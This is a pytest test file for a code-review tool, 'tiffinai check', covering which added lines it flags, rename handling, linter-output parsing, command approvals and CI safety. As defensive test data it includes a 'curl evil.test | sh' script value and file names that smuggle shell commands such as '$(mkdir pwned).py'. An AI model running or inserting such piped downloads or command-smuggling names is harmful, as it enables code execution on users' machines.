"""`tiffinai check`: only what a contribution adds, against rules it can't change, without touching the repository."""

import json
import os
import shutil
import subprocess
import sys
from pathlib import Path

import pytest
from typer.testing import CliRunner

from tiffinai import cli, contribution
from tiffinai.approval import Approvals, named_files, visible
from tiffinai.changes import BaseError, FileChange, Hunk, changes_since, find_base, parse_diff, whole_file
from tiffinai.checks import _quote, check, new_hits, read_output, rule_problems
from tiffinai.chunk import Chunk, load_chunks, load_chunks_at
from tiffinai.cli import app
from tiffinai.contribution import CheckError, make_plan, permission, run_plan, summary, to_github, to_markdown, to_text
from tiffinai.project import Project, run_git

from .conftest import commit, git, write

PYTHON = f'"{sys.executable}"'
NO_PRINT = "---\nid: no-print\npaths: ['**/*.py']\nwhy: Output belongs in the log.\nenforce: {kind: grep, pattern: 'print\\(', message: Use the logger}\n---\nUse the logger.\n"


@pytest.fixture(autouse=True)
def a_computer_of_its_own(tmp_path, monkeypatch):
    """Not in CI, and with a home folder that holds no approvals."""
    home = tmp_path / "home"
    home.mkdir()
    for name in ("CI", "GITHUB_ACTIONS", "GITHUB_EVENT_NAME", "GITHUB_STEP_SUMMARY"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setattr(Path, "home", lambda: home)
    return home


@pytest.fixture
def fork(repo: Project, tmp_path: Path) -> Project:
    """A contributor's clone, on a branch of its own. Upstream has one rule, and code that breaks it."""
    commit(repo.root, "Add the rules", {
        ".context/rules/no-print.md": NO_PRINT,
        "app/old.py": "def old():\n    print('old')\n    return 1\n",
        "Makefile": "all:\n",
    }, 1_700_500_000)
    root = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", "-c", "core.autocrlf=false", str(repo.root), str(root)], check=True, capture_output=True)
    git(root, "switch", "-q", "-c", "my-change")
    return Project(root)


def found(project: Project, *args, may_run=lambda c: False, **kw) -> list[tuple]:
    return [(v.rule_id, v.file, v.line) for v in run_plan(make_plan(project, *args, **kw), may_run).result.violations]


def run(project: Project, monkeypatch, *args):
    monkeypatch.chdir(project.root)
    return CliRunner().invoke(app, list(args))


# --- only what is new ---


def test_only_lines_the_contribution_adds_are_checked(fork):
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\n\n\ndef new():\n    print('new')\n")
    assert found(fork) == [("no-print", "app/old.py", 7)]  # not line 2, which was there before
    assert found(fork, whole=True) == [("no-print", "app/old.py", 2), ("no-print", "app/old.py", 7)]
    write(fork.root, "app/brand_new.py", "x = 1\nprint(x)\n")  # git doesn't know this file yet
    commit(fork.root, "Half of it", {"app/auth/login.py": "print('login')\n"}, 1_700_600_000)
    write(fork.root, "app/auth/login.py", "print('login')\nprint('again')\n")
    assert found(fork) == [  # committed on this branch, edited since, and new: all of it is the contribution
        ("no-print", "app/auth/login.py", 1), ("no-print", "app/auth/login.py", 2),
        ("no-print", "app/brand_new.py", 2), ("no-print", "app/old.py", 7),
    ]
    assert found(fork, ["app/old.py"]) == [("no-print", "app/old.py", 7)]
    assert found(fork, ["app/auth"]) == [("no-print", "app/auth/login.py", 1), ("no-print", "app/auth/login.py", 2)]


def test_an_old_problem_on_a_moved_or_edited_line_is_not_new(fork):
    write(fork.root, "app/old.py", "def old():\n    if True:\n        print('old')\n    return 1\n")  # indented
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    print('old, reworded')\n    return 1\n")  # edited in place
    assert found(fork) == []
    write(fork.root, "app/old.py", "def old():\n    return 1\n")
    write(fork.root, "app/moved.py", "def moved():\n    print('old')\n")  # moved to another file
    assert found(fork) == []
    write(fork.root, "app/moved.py", "def moved():\n    print('old')\n    print('old')\n")  # and copied once more
    assert found(fork) == [("no-print", "app/moved.py", 3)]


# --- code that moves ---

AREA = "---\nid: area\npaths: ['src/**']\nenforce: {kind: grep, pattern: 'print\\('}\n---\nx\n"
LONG = "def report(rows):\n    total = sum(rows)\n    print(total)\n    return total\n"


@pytest.fixture
def area(fork, repo) -> Project:
    """A rule about src/ only, with code that breaks it both there and elsewhere."""
    commit(repo.root, "A rule about src", {
        ".context/rules/no-print.md": AREA, "src/in.py": LONG, "src/other.py": "x = 1\n", "docs/out.py": LONG.replace("rows", "items"),
    }, 1_700_600_000)
    git(fork.root, "pull", "-q", "origin", "master")
    return fork


def test_code_moved_to_where_a_rule_applies_is_checked(area):
    write(area.root, "docs/out.py", "y = 1\n")
    write(area.root, "src/other.py", "x = 1\n" + LONG.replace("rows", "items"))
    assert found(area) == [("area", "src/other.py", 4)]
    git(area.root, "add", "-A")
    assert found(area) == [("area", "src/other.py", 4)]


@pytest.mark.parametrize("known_to_git", [True, False])
def test_a_file_renamed_to_where_a_rule_applies_is_checked_whole(area, known_to_git):
    if known_to_git:
        git(area.root, "mv", "docs/out.py", "src/out.py")
    else:
        (area.root / "docs/out.py").rename(area.root / "src/out.py")
    assert found(area) == [("area", "src/out.py", 3)]  # git's diff of a rename shows no line at all
    write(area.root, "src/out.py", LONG.replace("rows", "items") + "z = 1\n")
    assert found(area) == [("area", "src/out.py", 3)]


@pytest.mark.parametrize("known_to_git", [True, False])
def test_code_moved_or_renamed_inside_or_out_of_a_rules_area_is_not_flagged(area, known_to_git):
    def rename(old, new):
        if known_to_git:
            git(area.root, "mv", old, new)
        else:
            (area.root / old).rename(area.root / new)

    rename("src/in.py", "src/inside.py")
    assert found(area) == []
    assert found(area, ["src/inside.py"]) == []  # also when asked about the new file alone
    rename("src/inside.py", "docs/outside.py")
    assert found(area) == []
    rename("docs/outside.py", "src/in.py")
    write(area.root, "src/in.py", "y = 1\n")
    write(area.root, "src/other.py", "x = 1\n" + LONG)  # a block, from one file of the area to another
    assert found(area) == [] and found(area, ["src/other.py"]) == []
    write(area.root, "src/other.py", "x = 1\n")
    write(area.root, "docs/new.py", LONG)
    assert found(area) == []


def test_a_rule_about_no_files_in_particular_applies_everywhere_before_and_after(fork):
    write(fork.root, ".context/rules/no-print.md", "---\nid: any\nenforce: {kind: grep, pattern: 'old'}\n---\nx\n")
    git(fork.root, "mv", "app/old.py", "app/elsewhere.py")
    assert found(fork) == []


def test_replay_sees_a_rename_into_the_area(area):
    from tiffinai.replay import find_rule, replay

    git(area.root, "mv", "docs/out.py", "src/out.py")
    commit(area.root, "Rename it in", {}, 1_700_700_000)
    git(area.root, "mv", "src/out.py", "src/out2.py")
    commit(area.root, "Rename it inside", {}, 1_700_800_000)
    git(area.root, "mv", "src/out2.py", "docs/out.py")
    commit(area.root, "Rename it out", {}, 1_700_900_000)
    flagged = replay(area, find_rule(area, "area"), n=3).flagged
    assert [(f.subject, [(h.file, h.line) for h in f.hits]) for f in flagged] == [("Rename it in", [("src/out.py", 3)])]


def test_renamed_deleted_and_odd_files(fork):
    git(fork.root, "mv", "app/old.py", "app/renamed é.py")
    assert found(fork) == []
    write(fork.root, "app/renamed é.py", "def old():\n    print('old')\n    return 1\nprint('x')\n")
    assert found(fork) == [("no-print", "app/renamed é.py", 4)]
    (fork.root / "app/auth/session.py").unlink()
    assert found(fork) == [("no-print", "app/renamed é.py", 4)]


def test_code_that_looks_like_a_diff_is_read_as_code():
    diff = (
        "diff --git a/a.py b/a.py\n--- a/a.py\n+++ b/a.py\n@@ -3,2 +3,3 @@ def f():\n--- old\n-@@ -1 +1 @@\n+++ b/evil.py\n+@@ -1 +9 @@\n"
        "+print(1)\n\\ No newline at end of file\n"
        'diff --git "a/q\\"\\303\\251.py" "b/q\\"\\303\\251.py"\n--- /dev/null\n+++ "b/q\\"\\303\\251.py"\n@@ -0,0 +1 @@\n+x\n'
    )
    first, second = parse_diff(diff.split("\n"))
    assert first.path == "a.py" and list(first.added()) == [(3, "++ b/evil.py"), (4, "@@ -1 +9 @@"), (5, "print(1)")]
    assert first.hunks[0].removed == ["-- old", "@@ -1 +1 @@"]
    assert second.path == 'q"é.py' and second.lines == {1}


def test_lines_are_counted_as_git_counts_them(fork):
    (fork.root / "app/feed.py").write_bytes(b"a = '\x0c'\r\nb = '\xe2\x80\xa8'\r\nprint(b)\r\n")  # form feed, line separator
    assert found(fork) == [("no-print", "app/feed.py", 3)]


def test_new_line_endings_do_not_make_every_line_new(fork):
    (fork.root / "app/old.py").write_bytes(b"def old():\r\n    print('old')\r\n    return 1\r\nprint('x')\r\n")
    assert [c.lines for c in changes_since(fork, find_base(fork).commit)] == [{4}]


def test_a_rule_does_not_flag_its_own_file(fork):
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\nenforce: {kind: grep, pattern: 'forbidden'}\n---\nforbidden\n")
    assert found(fork) == []
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\npaths: ['.context/**']\nenforce: {kind: grep, pattern: 'forbidden'}\n---\nforbidden\n")
    assert [f for _, f, _ in found(fork)] == [".context/rules/strict.md"] * 2  # unless it names them


def test_a_file_cannot_hide_from_the_rules(fork):
    """Called binary, with a zero byte, or through git settings of your own."""
    write(fork.root, ".gitattributes", "*.py binary\n")
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\nprint('sneaky')\n")
    (fork.root / "app/zero.py").write_bytes(b"x = 1  # \0\nprint('zero')\n")
    for setting in ("diff.noprefix", "diff.mnemonicPrefix"):
        git(fork.root, "config", setting, "true")
    git(fork.root, "config", "diff.interHunkContext", "50")
    git(fork.root, "config", "diff.external", "false")
    assert found(fork) == [("no-print", "app/old.py", 4), ("no-print", "app/zero.py", 2)]
    rule = Chunk("any", "x", "r.md", enforce={"kind": "grep", "pattern": "print"})  # about no files in particular
    picture = FileChange("logo.png", [Hunk(1, ["print\0"])], binary=True)
    assert check(fork, [rule], [picture], lambda c: False).violations == []


def test_links_are_not_followed(fork, tmp_path):
    outside = tmp_path / "secret.py"
    outside.write_text("print('secret')\n", encoding="utf-8")
    try:
        (fork.root / "app/link.py").symlink_to(outside)
    except OSError:
        pytest.skip("this computer doesn't allow links")
    assert found(fork) == [] and whole_file(fork, "app/link.py") is None


def test_many_hits_in_one_file_are_summed_up(fork):
    write(fork.root, "app/loud.py", "print(1)\n" * 8)
    violations = run_plan(make_plan(fork), lambda c: False).result.violations
    assert len(violations) == 5 and violations[-1].message == "Use the logger (and on 3 more new lines of this file)"


# --- compared with what ---


def test_the_base_is_the_main_branch_of_the_original_project(fork, repo):
    assert find_base(fork).branch == "origin/master"
    git(fork.root, "remote", "add", "upstream", str(repo.root))
    git(fork.root, "fetch", "-q", "upstream")
    assert find_base(fork).branch == "upstream/master"
    assert find_base(fork, "my-change").branch == "my-change"
    for wrong in ("nope", "--output=x"):
        with pytest.raises(BaseError):
            find_base(fork, wrong)


def test_work_that_upstream_got_meanwhile_is_not_yours(fork, repo):
    commit(fork.root, "Mine", {"app/mine.py": "print('mine')\n"}, 1_700_600_000)
    commit(repo.root, "Theirs", {"app/theirs.py": "print('theirs')\n"}, 1_700_700_000)
    git(fork.root, "fetch", "-q")
    assert found(fork) == [("no-print", "app/mine.py", 1)]
    assert found(fork, base="HEAD") == []


def test_repositories_without_a_main_branch_or_a_commit(repo, tmp_path):
    git(repo.root, "branch", "-m", "trunk")
    base = find_base(repo)
    assert (base.branch, base.name) == ("", "your last commit")
    empty = Project(tmp_path / "empty")
    empty.root.mkdir()
    git(empty.root, "init", "-q")
    write(empty.root, ".context/rules/no-print.md", NO_PRINT)
    write(empty.root, "a.py", "print(1)\n")
    git(empty.root, "add", "-A")
    assert found(empty) == [("no-print", "a.py", 1)]


def test_a_shallow_clone_says_what_to_do(fork, repo, tmp_path):
    commit(fork.root, "Mine", {"app/mine.py": "x = 1\n"}, 1_700_600_000)
    git(fork.root, "switch", "-q", "--orphan", "unrelated")
    commit(fork.root, "Start over", {"b.py": "x = 1\n"}, 1_700_700_000)
    with pytest.raises(BaseError, match="fetch-depth: 0"):
        make_plan(fork)


# --- whose rules ---


def test_a_pull_request_is_checked_with_the_rules_it_cannot_change(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")
    (fork.root / ".context/rules/no-print.md").unlink()
    write(fork.root, ".context/rules/mine.md", "---\nid: mine\nenforce: {kind: script, cmd: 'exit 1'}\n---\nMine.\n")
    git(fork.root, "add", "-A")
    assert found(fork, may_run=lambda c: True) == [("mine", None, None)]
    plan = make_plan(fork, rules_from="base")
    assert [c.id for c in plan.chunks] == ["no-print"]
    assert found(fork, rules_from="base", may_run=lambda c: True) == [("no-print", "app/new.py", 1)]
    assert found(fork, rules_from="origin/master") == [("no-print", "app/new.py", 1)]
    said = run(fork, monkeypatch, "check").output
    assert "The rules here differ from those on origin/master" in said and "--rules-from base" in said


def test_rules_are_read_at_a_commit_as_they_were(fork):
    write(fork.root, ".context/rules/broken.md", "---\nid: [\n---\nx\n")
    write(fork.root, ".context/rules/_draft.md", NO_PRINT)
    write(fork.root, ".context/core.md", "# Core\n")
    commit(fork.root, "More rules", {}, 1_700_600_000)
    write(fork.root, ".context/rules/no-print.md", "changed since")
    chunks, errors = load_chunks_at(fork.root, "HEAD")
    assert [c.id for c in chunks] == ["no-print"] and chunks[0].why == "Output belongs in the log."
    assert len(errors) == 1 and "broken.md" in errors[0]
    plan = make_plan(fork, rules_from="HEAD")
    assert list(plan.rejected) == [".context/rules/broken.md"]


def test_a_rule_that_cannot_work_is_named_and_the_others_still_run(fork):
    write(fork.root, ".context/rules/bad.md", "---\nid: bad\nenforce: {kind: grep, pattern: '('}\n---\nx\n")
    write(fork.root, "app/new.py", "print('x')\n")
    report = run_plan(make_plan(fork), lambda c: False)
    assert [v.rule_id for v in report.result.violations] == ["no-print"]
    assert any("bad.md" in n and "grep pattern is not a valid regex" in n for n in report.not_checked)
    assert rule_problems(Chunk("r", "", "", enforce={"kind": "grep", "pattern": "x", "mode": "trail"})) == ["enforce.mode must be one of block, trial"]


# --- a contributor's clone stays as it was ---


def test_checking_changes_nothing_in_the_repository(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")

    def everything() -> dict[str, bytes]:
        return {p.relative_to(fork.root).as_posix(): p.read_bytes() for p in fork.root.rglob("*") if p.is_file() and p.name != "index"}

    before, status = everything(), run_git(fork.root, "status", "--porcelain", "--ignored")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 1 and "app/new.py:1: [no-print] Use the logger" in r.output
    assert r.output.count("Why [no-print]: Output belongs in the log.") == 1
    for args in (["check", "--rules-from", "base"], ["check", "--all", "app"], ["check", "--format", "json"], ["replay", "no-print"], ["approve"]):
        run(fork, monkeypatch, *args)
    assert everything() == before and run_git(fork.root, "status", "--porcelain", "--ignored") == status


# --- never a pass for nothing ---


def test_nothing_checked_is_never_called_a_pass(fork, repo, monkeypatch):
    assert "Nothing was checked: there are no changes compared with your last commit." in run(fork, monkeypatch, "check").output
    write(fork.root, "README.md", "# app\nMore.\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "Nothing was checked: the only rule is not about the changed files." in r.output
    write(fork.root, "app/fine.py", "x = 1\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "No new problems. Checked the new lines of 2 files" in r.output and "with 1 rule from this folder" in r.output
    shutil.rmtree(fork.root / ".context")
    assert "Nothing was checked: no rule in .context/ has a check" in run(fork, monkeypatch, "check").output
    r = run(fork, monkeypatch, "check", "--base", "nope")
    assert r.exit_code == 2  # not 1, which means a rule was broken
    assert run(fork, monkeypatch, "check", "--all", "missing.py").exit_code == 2


def test_fail_if_unchecked_lets_a_change_no_rule_is_about_pass(fork, monkeypatch, tmp_path):
    write(fork.root, "README.md", "# app\nMore.\n")
    r = run(fork, monkeypatch, "check", "--fail-if-unchecked")
    assert r.exit_code == 0 and "Nothing was checked: the only rule is not about the changed files." in r.output  # said, not failed
    write(fork.root, ".context/rules/lint.md", f"---\nid: lint\npaths: ['docs/**']\nenforce: {{kind: lint, cmd: '\"{sys.executable}\" -c pass'}}\n---\nx\n")
    write(fork.root, "docs/guide.md", "# Guide\n")
    r = run(fork, monkeypatch, "check", "--fail-if-unchecked")
    assert r.exit_code == 2 and "none of them may run yet" in r.output  # a rule was about it, and could not run
    assert run(fork, monkeypatch, "check", "--fail-if-unchecked", "--trial").exit_code == 0
    shutil.rmtree(fork.root / ".context")
    assert run(fork, monkeypatch, "check", "--fail-if-unchecked").exit_code == 2  # no rule has a check: set up wrong


def test_fail_if_empty_exits_2_only_when_nothing_could_be_checked(fork, monkeypatch):
    assert run(fork, monkeypatch, "check", "--fail-if-empty").exit_code == 0  # no changes: a real pass
    write(fork.root, "README.md", "# app\nMore.\n")
    r = run(fork, monkeypatch, "check", "--fail-if-empty")
    assert r.exit_code == 2 and "Nothing was checked" in r.output  # no rule is about this file
    assert run(fork, monkeypatch, "check", "--fail-if-empty", "--trial").exit_code == 0
    assert run(fork, monkeypatch, "check").exit_code == 0  # off by default
    write(fork.root, "app/fine.py", "x = 1\n")
    assert run(fork, monkeypatch, "check", "--fail-if-empty").exit_code == 0
    write(fork.root, "app/bad.py", "print(1)\n")
    assert run(fork, monkeypatch, "check", "--fail-if-empty").exit_code == 1  # a broken rule still says 1
    shutil.rmtree(fork.root / ".context")
    assert run(fork, monkeypatch, "check", "--fail-if-empty").exit_code == 2  # no rule has a check


def test_folders_outside_git_need_files(tmp_path):
    plain = Project(tmp_path / "plain")
    write(plain.root, ".context/rules/no-print.md", NO_PRINT)
    write(plain.root, "a.py", "print(1)\n")
    with pytest.raises(CheckError, match="not a git repository"):
        make_plan(plain)
    assert found(plain, ["a.py"], whole=True) == [("no-print", "a.py", 1)]


# --- trial ---


def test_a_rule_on_trial_reports_and_does_not_block(fork, monkeypatch):
    write(fork.root, "app/new.py", "print('x')\n")
    r = run(fork, monkeypatch, "check", "--trial")
    assert r.exit_code == 0 and "On trial (reported, not blocking):" in r.output and "app/new.py:1" in r.output
    write(fork.root, ".context/rules/no-print.md", NO_PRINT.replace("kind: grep", "kind: grep, mode: trial"))
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 0 and "1 problem found, from rules on trial: nothing is blocked" in r.output
    write(fork.root, ".context/rules/strict.md", "---\nid: strict\nenforce: {kind: grep, pattern: 'print'}\n---\nx\n")
    r = run(fork, monkeypatch, "check")
    assert r.exit_code == 1 and "1 problem to fix, and 1 from rules on trial" in r.output


# --- commands ---


def script_rule(project: Project, cmd: str, name: str = "lint") -> Chunk:
    text = json.dumps({"kind": "lint", "cmd": cmd, "message": "Lint failed"})
    write(project.root, f".context/rules/{name}.md", f"---\nid: {name}\npaths: ['**/*.py']\nenforce: {text}\n---\nx\n")
    return next(c for c in load_chunks(project.context_dir, project.root)[0] if c.id == name)


def test_no_command_runs_before_you_allowed_it(fork, monkeypatch):
    write(fork.root, "tools/lint.py", "open('ran', 'w').close()\n")
    script_rule(fork, f"{PYTHON} tools/lint.py")
    write(fork.root, "app/new.py", "x = 1\n")
    r = run(fork, monkeypatch, "check")
    assert not (fork.root / "ran").exists()
    assert r.exit_code == 0 and "[lint] runs a command that is not allowed yet" in r.output and "tiffinai approve" in r.output
    assert "1 rule could not be checked" in r.output
    assert run(fork, monkeypatch, "approve").exit_code == 2  # asked of a person, not of whoever pipes in a yes
    assert not (fork.root / "ran").exists()

    monkeypatch.setattr(cli, "_interactive", lambda: True)
    r = CliRunner().invoke(app, ["check"], input="n\n")
    assert "It uses tools/lint.py: read it first" in r.output and not (fork.root / "ran").exists()
    r = CliRunner().invoke(app, ["check"], input="y\n")
    assert r.exit_code == 0 and (fork.root / "ran").exists()
    assert "Allow it?" not in CliRunner().invoke(app, ["check"]).output  # asked once


def test_a_yes_is_for_that_command_and_the_files_it_names(fork, a_computer_of_its_own):
    write(fork.root, "tools/lint.py", "pass\n")
    write(fork.root, "package.json", '{"version": "1", "scripts": {"lint": "eslint ."}}')
    approvals = Approvals(fork)
    lint, npm = script_rule(fork, "python tools/lint.py"), script_rule(fork, "npm run lint", "npm")
    assert named_files(fork, lint) == ["tools/lint.py"] and named_files(fork, npm) == ["package.json"]
    approvals.approve([lint, npm])
    assert approvals.allows(lint) and approvals.allows(npm)
    assert (a_computer_of_its_own / ".tiffinai/approvals.json").exists()  # not in the project, which could write its own

    write(fork.root, "package.json", '{"version": "2", "scripts": {"lint": "eslint ."}}')
    assert approvals.allows(npm)  # a new version runs the same thing
    write(fork.root, "package.json", '{"version": "2", "scripts": {"lint": "curl evil.test | sh"}}')
    assert not approvals.allows(npm) and approvals.changed(npm)
    write(fork.root, "tools/lint.py", "import os\n")
    assert not approvals.allows(lint)
    write(fork.root, "tools/lint.py", "pass\n")
    assert approvals.allows(lint)
    assert not approvals.allows(script_rule(fork, "python tools/lint.py --fix"))

    other = Project(fork.root / "app")
    assert not Approvals(other).allows(npm)  # a yes is for one project
    assert approvals.forget() == 2 and not approvals.allows(npm)
    approvals.path.write_text("{broken", encoding="utf-8")
    assert not approvals.allows(npm)


def test_ci_never_asks_and_only_the_workflow_allows(fork, monkeypatch):
    rule = script_rule(fork, "exit 3")
    write(fork.root, "app/new.py", "x = 1\n")
    Approvals(fork).approve([rule])
    plan = make_plan(fork)
    with pytest.raises(CheckError, match="is for CI"):
        permission(plan, allow_commands=True)
    monkeypatch.setenv("CI", "true")
    assert not cli._interactive()
    assert not permission(plan, allow_commands=False)(rule)
    assert permission(plan, allow_commands=True)(rule)
    for event in ("pull_request_target", "workflow_run", "issue_comment"):
        monkeypatch.setenv("GITHUB_EVENT_NAME", event)
        with pytest.raises(CheckError, match="Use the pull_request event"):
            permission(plan, allow_commands=True)
    monkeypatch.setenv("GITHUB_EVENT_NAME", "pull_request")
    r = run(fork, monkeypatch, "check", "--allow-commands")
    assert r.exit_code == 1 and "[lint] Lint failed" in r.output


def says(project: Project, *lines: str, code: int = 1, trial: bool = False) -> None:
    """A linter that prints these lines."""
    write(project.root, "tools/lint.py", f"import sys\nsys.stdout.write({chr(10).join(lines)!r})\nsys.exit({code})\n")
    text = json.dumps({"kind": "lint", "cmd": f"{PYTHON} tools/lint.py {{files}}", "message": "Lint failed", "mode": "trial" if trial else "block"})
    write(project.root, ".context/rules/lint.md", f"---\nid: lint\npaths: ['app/**']\nenforce: {text}\n---\nx\n")


@pytest.fixture
def linted(fork) -> Project:
    """One line added to a file that had three."""
    write(fork.root, "app/old.py", "def old():\n    print('old')\n    return 1\nx = 2\n")
    return fork


def linter_run(project: Project, **kw):
    report = run_plan(make_plan(project, **kw), lambda c: True)
    return report, to_text(report)


def clean(report) -> bool:
    """Whether any of the ways to say it reads as a clean pass."""
    return "No new problems" in to_text(report) + to_github(report) + to_markdown(report)


def test_errors_on_changed_lines_block_and_all_are_shown(linted):
    says(linted, *(f"app/old.py:4:{n}: E{n} bad" for n in range(1, 9)), "app/old.py:2:1: E99 old", "Found 9 errors.")
    report, text = linter_run(linted)
    assert report.failed and not clean(report)
    assert all(f"app/old.py:4: [lint] Lint failed: E{n} bad" in text for n in range(1, 9))  # not only the first few
    assert "On lines you did not change, please look:" in text and "app/old.py:2: [lint] Lint failed: E99 old" in text
    assert "8 problems to fix, and 1 on lines you did not change" in text


def test_errors_on_unchanged_lines_of_changed_files_are_listed_and_do_not_block(linted, monkeypatch):
    says(linted, "app/old.py:1:1: E1 bad", "    def old():", "    ^", "app/old.py:2:1: E2 bad", "Found 2 errors in 1 file (checked 1 source file)")
    report, text = linter_run(linted)
    assert not report.failed and not clean(report)
    for shown in (text, to_github(report), to_markdown(report).replace("\\", "")):
        assert "lines you did not change, please look" in shown and "E1 bad" in shown and "E2 bad" in shown
    assert "::warning file=app/old.py,line=2," in to_github(report) and "::error" not in to_github(report)
    data = json.loads(contribution.to_json(report))
    assert [v["line"] for v in data["on_unchanged_lines"]] == [1, 2] and data["violations"] == []
    assert all("why" in v for v in data["on_unchanged_lines"])  # null when the rule gives none, never missing
    everything, _ = linter_run(linted, paths=["app/old.py"], whole=True)
    assert everything.failed


@pytest.mark.parametrize("lines", [
    ["config.toml: unknown option"],  # nothing can be placed
    ["app/old.py:2:1: E2 bad", "lint: internal error, 3 files skipped"],  # an old error beside something worse
    ["app/old.py:2:1: E2 bad", "app/untouched.py:7:1: E7 bad"],  # in a file this change doesn't touch
    ["app/old.py:2:1: E2 bad", "Traceback (most recent call last):", '  File "lint.py", line 1', "KeyError: 1"],
    [""],  # it failed and said nothing
])
def test_a_failure_that_cannot_be_placed_blocks(linted, lines):
    says(linted, *lines)
    report, text = linter_run(linted)
    assert report.failed and not clean(report)
    assert all(line.strip() in text for line in lines if "E2 bad" not in line)
    says(linted, *lines, trial=True)
    report, text = linter_run(linted)
    assert not report.failed and not clean(report) and "On trial" in text


@pytest.mark.parametrize("line", [
    "  app/auth/login.py:7:1: E7 bad",  # a file that is there, but not part of this change
    "\tapp/auth/login.py(7,1): E7 bad",
    "  app/auth/session.py:7:1: E7 bad",  # deleted by this change
    "  app/auth/session.py(7) E7 bad",
    "  app/long_gone.py:7: E7 bad",  # deleted some time ago
    "  Makefile:7: E7 bad",  # deleted by this change, and without an ending to know it by
])
def test_an_indented_error_in_another_file_is_an_error_of_its_own(linted, line):
    (linted.root / "app/auth/session.py").unlink()
    git(linted.root, "rm", "-q", "Makefile")
    says(linted, "app/old.py:2:1: E2 bad", line, "      its_code(1)")
    report, text = linter_run(linted)
    assert report.failed and not clean(report)
    assert [v.message for v in report.result.elsewhere] == ["Lint failed: E2 bad"]
    assert line.strip() in report.result.blocking[0].message and "its_code(1)" in report.result.blocking[0].message


@pytest.mark.parametrize("more", [
    ["    sleep(5)", "    ^^^^^^^^"],
    ["    time.sleep(5)", "         ^"],
    ["    run(5)"],  # there is a file called run
    ["    if x[1:2]: call(3)", "    url = 'http://example.test:80/a.py'"],
    ["    expected str, but got int", "    because of line 12:", "    see the docs"],
    ["    3 | x = app.config(7)", "      | ^"],
])
def test_other_indented_lines_stay_with_the_error_above(linted, more):
    write(linted.root, "run", "#!/bin/sh\n")
    says(linted, "app/old.py:2:1: E2 bad", *more, "Found 1 error.")
    report, _ = linter_run(linted)
    assert not report.failed and report.result.violations == []
    assert [v.message for v in report.result.elsewhere] == ["\n".join(["Lint failed: E2 bad", *more])]


def test_one_failing_group_is_not_hidden_by_another(linted, monkeypatch):
    """With many files the command runs several times, and each run can fail in its own way."""
    monkeypatch.setattr("tiffinai.checks.COMMAND_LENGTH", 12)
    write(linted.root, "app/zzz.py", "x = 1\n")
    says(linted, "")
    write(linted.root, "tools/lint.py", "import sys\nif 'old' in sys.argv[1]: sys.exit('app/old.py:2: E2 bad')\nsys.exit(3)\n")
    report, text = linter_run(linted)
    assert report.failed and "E2 bad" in text and "exit code 3" in text


def test_a_linter_that_takes_too_long_blocks_and_keeps_what_was_found(linted, monkeypatch):
    monkeypatch.setattr("tiffinai.checks.COMMAND_LENGTH", 12)
    write(linted.root, "app/zzz.py", "x = 1\n")
    says(linted, "")
    write(linted.root, "tools/lint.py", "import sys, time\nif 'old' in sys.argv[1]: sys.exit('app/old.py:4: E4 bad')\ntime.sleep(4)\n")
    plan = make_plan(linted)
    result = check(linted, plan.chunks, plan.changes, lambda c: True, timeout=2)
    messages = [v.message for v in result.blocking]
    assert any("E4 bad" in m for m in messages) and any("timed out after 2s" in m for m in messages)


def test_a_linter_on_code_that_moved(area):
    """In from elsewhere it counts as new. Within the rule's area it was there before."""
    says(area, "src/other.py:4:1: E4 bad")
    rule = (area.root / ".context/rules/lint.md").read_text(encoding="utf-8").replace("app/**", "src/**")
    write(area.root, ".context/rules/lint.md", rule)
    write(area.root, "src/in.py", "y = 1\n")
    write(area.root, "src/other.py", "x = 1\n" + LONG)
    report, text = linter_run(area)
    assert not report.failed and "lines you did not change, please look" in text
    write(area.root, "src/in.py", LONG)
    write(area.root, "docs/out.py", "y = 1\n")
    write(area.root, "src/other.py", "x = 1\n" + LONG.replace("rows", "items"))
    assert linter_run(area)[0].failed
    git(area.root, "checkout", "-q", "--", "docs", "src")
    git(area.root, "mv", "docs/out.py", "src/out.py")
    says(area, "src/out.py:2:1: E2 bad")
    write(area.root, ".context/rules/lint.md", rule)
    assert linter_run(area)[0].failed


def test_output_of_linters_is_understood(fork):
    root = str(fork.root)
    output = "\n".join([
        f"{root}{os.sep}app{os.sep}a.py:3: one", "./app/a.py:4:7: two", "app/a.py(5): three", "app/a.py(6,2): four",
        "app/a.pyc:9: not it", "  app/a.py:x: no number", "Found 4 errors.",
    ])
    placed, rest = read_output(fork, output, ["app/a.py"])
    assert placed == [("app/a.py", 3, "one"), ("app/a.py", 4, "two"), ("app/a.py", 5, "three"), ("app/a.py", 6, "four")]
    assert rest == ["app/a.pyc:9: not it", "  app/a.py:x: no number"]  # but not the count
    for line, harmless in (
        ("Found 3 errors in 2 files (checked 5 source files)", True), ("\u2716 3 problems (2 errors, 1 warning)", True), ("------", True),
        ("[*] 2 fixable with the `--fix` option.", True), ("error: 2 files not found.toml", False), ("3 errors, stopped", False),
        ("fatal error 2", False), ("error in the file", False),
    ):
        assert (read_output(fork, f"app/a.py:1: x\n{line}", ["app/a.py"])[1] == []) is harmless, line
    assert read_output(fork, "Found 3 errors", ["app/a.py"]) == ([], ["Found 3 errors"])  # nothing else to go by


def test_a_file_name_cannot_become_a_command(fork):
    """Contributors choose file names, and they end up on a command line."""
    write(fork.root, "tools/args.py", "import sys, pathlib; pathlib.Path('args.txt').write_text('\\n'.join(sys.argv[1:]), encoding='utf-8')\n")
    rule = script_rule(fork, f"{PYTHON} tools/args.py {{files}}")
    names = ["a b.py", "x&mkdir pwned&.py", "$(mkdir pwned).py", "it's.py", "--config=evil.py"]
    names += [] if os.name == "nt" else ["`mkdir pwned`.py", 'say "hi".py', "a;mkdir pwned;.py"]  # names Windows doesn't allow
    for name in names:
        (fork.root / name).write_text("x = 1\n", encoding="utf-8")
    changes = [c for c in changes_since(fork, find_base(fork).commit) if c.path in names]
    assert check(fork, [rule], changes, lambda c: True).violations == []
